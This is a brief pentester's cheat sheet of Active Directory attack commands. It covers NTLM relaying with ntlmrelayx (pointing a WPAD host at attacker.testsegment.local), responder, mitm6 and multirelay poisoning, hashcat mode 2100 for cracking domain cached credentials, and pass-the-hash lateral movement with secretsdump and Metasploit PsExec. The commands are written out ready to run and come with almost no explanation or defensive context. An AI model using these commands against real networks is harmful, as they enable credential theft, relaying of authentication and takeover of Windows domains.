
Domain cached credentials hashcat switch  
hashcat -m2100

**Ntlmrelayx**  
python ntlmrelayx.py -6 -wh attacker.testsegment.local -tf targets.txt -socks -smb2support  

-relaying ldap will not be possible if ldap signing is enabled , which is the most environments.  
-reliable tools to use with sockets created with ntlmrelayx are smbclient.py and secretsdump.py.  


python responder -I eth0 -rv  
python mitm6.py -d testsegment.local  
python multirelay -t <target> -u ALL ( or you can specify a username here )  
  
- Crack cached domain credentials with hashcat  
- Use pass the hash techniques with local machine hashes found in secrets dump to laterally move around the network  
- Use PSexec module in metasploit with local computer account hashes ($acounts) and local user sam hashes  


